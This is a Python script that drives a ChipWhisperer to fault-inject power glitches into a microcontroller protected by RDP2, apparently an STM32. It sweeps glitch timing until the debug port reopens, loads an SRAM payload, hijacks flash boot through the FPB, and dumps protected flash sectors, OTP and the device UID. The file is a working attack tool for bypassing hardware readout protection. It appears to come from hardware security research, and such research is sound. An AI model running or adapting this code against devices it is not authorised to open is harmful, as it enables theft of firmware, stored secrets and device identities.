#!/usr/bin/env python
"""fpb_flashopen_sweep.py - hunt for a glitch landing that opens FLASH access.

Context (FINDINGS 2026-11-16): our proven landing (VCAP-rise anchor, ~193us,
rep 11) opens the DEBUG latch (SWD works, RDP reads 0xff) but stage2 flash
reads still hardfault - the flash-access enforcement stays RDP2. Joe Grand's
downgrade2 implies SOME landing corrupts the flash-access latch too. This
sweep tests that directly, caps-off, no remanence needed:

  per trial (fixed ext+rep):
    1. land: power-cycle glitch shots until SWD opens + RDP==0xff (budget G_BUDGET)
    2. SWD: load payload_f2.bin @0x20000000 + verify
    3. SYSRESETREQ w/ BOOT0 high (dead-BOOT1 = SRAM boot) -> stage1 arms FPB
    4. clean release (DEMCR=0, C_DEBUGEN clear, ST-Link USB reset)
    5. BOOT0 low + NRST -> flash-boot -> FPB redirect -> stage2
    6. ORACLE: UART 0x55 -> 'stage 2' greeting, then ONE CMD_READCRC of 32B
       @0x08008000 (storage sector 2). CRC-valid = FLASH OPEN.
  on success: dump ALL regions (storage s2/s3, OTP, UID), hold power, exit.

Order: reps [G_REPS] , ext nearest-to-G_CENTER first (cheap landings test the
stochastic-same-landing hypothesis first, then broaden).
Log: campaigns/flashopen_<ts>.csv  + stdout.
"""
import os, sys, time, struct, csv, random
from datetime import datetime
import chipwhisperer as cw
import fpb_jg_dump as J          # swd helpers, uart protocol (importable module)

HERE = os.path.dirname(os.path.abspath(__file__))
PAYLOAD = open(os.path.join(HERE, 'bin', 'payload_f2.bin'), 'rb').read()
FP_CTRL = 0xE0002000
NRST = 'tio4'

REPS    = [int(x) for x in os.environ.get('G_REPS', '11,14,17,20,8,24').split(',')]
EXT_LO  = int(os.environ.get('G_EXT_LO', '18500'))
EXT_HI  = int(os.environ.get('G_EXT_HI', '19800'))
EXT_ST  = int(os.environ.get('G_EXT_ST', '15'))
CENTER  = int(os.environ.get('G_CENTER', '19300'))
BUDGET  = int(os.environ.get('G_BUDGET', '250'))          # shots per trial
OFF_MS  = float(os.environ.get('G_OFF_MS', '200'))
MAXTRIALS = int(os.environ.get('G_MAXTRIALS', '600'))
REGIONS = J.REGIONS                                           # s2,s3,otp,uid


def exts_nearest_first():
    xs = list(range(EXT_LO, EXT_HI + 1, EXT_ST))
    xs.sort(key=lambda x: abs(x - CENTER))
    return xs


def setup():
    scope = cw.scope(); scope.clock.clkgen_freq = 100e6
    for _ in range(30):
        if scope.clock.adc_locked: break
        time.sleep(0.2)
    try:
        scope.clock.adc_src = 'clkgen_x1'; scope.clock.reset_adc()
        time.sleep(0.3); scope.adc.timeout = 0.5
    except Exception:
        pass
    scope.adc.samples = 24400; scope.adc.offset = 0
    scope.adc.basic_mode = 'rising_edge'; scope.adc.decimate = 10
    g = scope.glitch
    g.clk_src = 'clkgen'; g.output = 'enable_only'; g.trigger_src = 'ext_single'
    g.width = 40; g.offset = -45
    scope.io.glitch_lp = True; scope.io.glitch_hp = False
    scope.trigger.triggers = 'tio3'; scope.io.tio3 = 'high_z'
    scope.io.tio1 = True; scope.io.tio2 = 'high_z'
    setattr(scope.io, NRST, 'high_z')
    scope.io.target_pwr = True; time.sleep(0.3)
    return scope


def land(scope, ext, rep, budget):
    """Fixed-param glitch shots until SWD opens at RDP1. True/shotcount."""
    g = scope.glitch
    g.repeat = rep
    for shot in range(1, budget + 1):
        setattr(scope.io, NRST, 'high_z')
        scope.io.target_pwr = False; time.sleep(OFF_MS / 1000.)
        g.ext_offset = ext; scope.arm(); scope.io.target_pwr = True
        try: scope.capture()
        except Exception: pass
        time.sleep(0.03)
        if J.swd_try() is not None:
            try:
                if J.rdp_of() == 0xff:
                    return True, shot
            except Exception:
                pass
    return False, budget


def load_payload():
    for i in range(0, len(PAYLOAD), 4):
        J._dev.set_mem32(0x20000000 + i,
                         struct.unpack('<I', PAYLOAD[i:i+4].ljust(4, b'\0'))[0])
    rb = b''.join(struct.pack('<I', J._dev.get_mem32(0x20000000 + i))
                  for i in range(0, len(PAYLOAD), 4))[:len(PAYLOAD)]
    return rb == PAYLOAD


def arm_fpb(scope):
    scope.io.tio1 = True; time.sleep(0.01)
    J.sysreset(); J.swd_open(); time.sleep(0.1)
    fpc = J._dev.get_mem32(FP_CTRL); rdp = J.rdp_of()
    return (fpc & 1) == 1 and rdp == 0xff, fpc, rdp


def detach():
    J._dev.set_mem32(0xE000EDFC, 0)
    J._dev.set_mem32(0xE000EDF0, 0xA05F0000)
    time.sleep(0.02)
    J.swd_release()


def flashboot_probe(scope):
    """BOOT0 low + NRST -> stage2? returns (greeted, read_ok, detail)."""
    scope.io.tio1 = False; time.sleep(0.02)
    setattr(scope.io, NRST, 'gpio_low'); time.sleep(0.05)
    setattr(scope.io, NRST, 'high_z'); time.sleep(0.3)
    ser = J.ser_open()
    greet = b''
    for _ in range(12):
        ser.reset_input_buffer(); ser.write(b'\x55'); ser.flush()
        time.sleep(0.08)
        greet = ser.read(64)
        if b'stage 2' in greet: break
    if b'stage 2' not in greet:
        return False, False, repr(greet)[:40]
    try:
        data = J.read_retry(ser, 0x08008000, 32, timeout=4)
        return True, True, data.hex()
    except Exception as e:
        return True, False, f'greet-ok read-fail {type(e).__name__}'


def dump_all(scope):
    ser = J.ser_open()
    os.makedirs(os.path.join(HERE, 'dumps'), exist_ok=True)
    for name, addr, length in REGIONS:
        try:
            data = J.read_data(ser, addr, length)
            if name == 'uid':
                data = b''.join(reversed([data[i:i+4] for i in range(0, 12, 4)]))
            fp = os.path.join(HERE, 'dumps', f'flashopen_{name}_{addr:08x}.bin')
            open(fp, 'wb').write(data)
            nonff = sum(1 for b in data if b != 0xFF)
            print(f'[+] {name} {length}B non-FF={nonff} -> {fp}', flush=True)
        except Exception as e:
            print(f'[!] {name} failed: {e}', flush=True)


def cw_recover():
    os.system("/home/tdaly/.cwvenv/bin/python -c \""
              "import fcntl,os,re,subprocess\n"
              "m=re.search(r'Bus (\\d+) Device (\\d+): ID 2b3e:ace2',"
              "subprocess.run(['lsusb'],capture_output=True,text=True).stdout)\n"
              "p=f'/dev/bus/usb/{m.group(1)}/{m.group(2)}'"
              ";fd=os.open(p,os.O_WRONLY);fcntl.ioctl(fd,21780,0);os.close(fd)\""
              " >/dev/null 2>&1")
    time.sleep(2)


def main():
    print('=' * 66)
    print(f'flash-open landing sweep: reps {REPS}  ext {EXT_LO}-{EXT_HI}/{EXT_ST}'
          f' (center {CENTER})  budget {BUDGET} shots/trial', flush=True)
    print('=' * 66, flush=True)
    os.makedirs('campaigns', exist_ok=True)
    logp = os.path.join('campaigns', f'flashopen_{datetime.now():%Y%m%d_%H%M%S}.csv')
    lw = csv.writer(open(logp, 'w', newline=''))
    lw.writerow(['trial', 'ext', 'us', 'rep', 'shots', 'landed', 'payload',
                 'fpb', 'greeted', 'flash_open', 'detail'])

    scope = setup()
    trial = 0
    try:
        for rep in REPS:
            for ext in exts_nearest_first():
                trial += 1
                if trial > MAXTRIALS: return
                t0 = time.time()
                row = [trial, ext, round(ext / 100, 2), rep]
                try:
                    landed, shots = land(scope, ext, rep, BUDGET)
                    row += [shots, landed]
                    if not landed:
                        print(f'  #{trial} ext={ext} rep={rep}: NO-LAND '
                              f'({shots} shots)', flush=True)
                        lw.writerow(row + ['', '', '', '', 'no-land']); continue
                    ok = load_payload()
                    row += [ok]
                    if not ok:
                        lw.writerow(row + ['', '', '', '', 'payload-verify-fail']); continue
                    armed, fpc, rdp = arm_fpb(scope)
                    row += [f'0x{fpc:03x}/{rdp:02x}']
                    if not armed:
                        lw.writerow(row + ['', '', '', 'fpb-fail']); continue
                    detach()
                    greeted, opened, detail = flashboot_probe(scope)
                    row += [greeted, opened, detail[:60]]
                    print(f'  #{trial} ext={ext} rep={rep}: landed#{shots} '
                          f'greet={greeted} FLASH={"OPEN" if opened else "closed"}'
                          f' ({time.time()-t0:.0f}s)', flush=True)
                    if opened:
                        lw.writerow(row); open(logp + '.HIT', 'w').write(str(row))
                        print('\n[***] FLASH ACCESS OPEN at ext='
                              f'{ext} ({ext/100:.2f}us) rep={rep} - DUMPING ALL',
                              flush=True)
                        try: os.system("spd-say -r -10 'flash open' 2>/dev/null &")
                        except Exception: pass
                        dump_all(scope)
                        scope.io.tio1 = True
                        print('[.] power held (BOOT0 high). DONE.', flush=True)
                        return
                except Exception as e:
                    print(f'  #{trial} ext={ext} rep={rep}: EXC {type(e).__name__}'
                          f' {e} -> cw recover', flush=True)
                    row += [f'exc:{type(e).__name__}']
                    try: J.swd_release()
                    except Exception: pass
                    try: scope.dis()
                    except Exception: pass
                    cw_recover()
                    scope = setup()
                lw.writerow(row)
    finally:
        print(f'[=] sweep done: {trial} trials -> {logp}', flush=True)
        try:
            scope.io.glitch_lp = False; scope.io.target_pwr = 'high_z'
            scope.dis()
        except Exception:
            pass


if __name__ == '__main__':
    main()
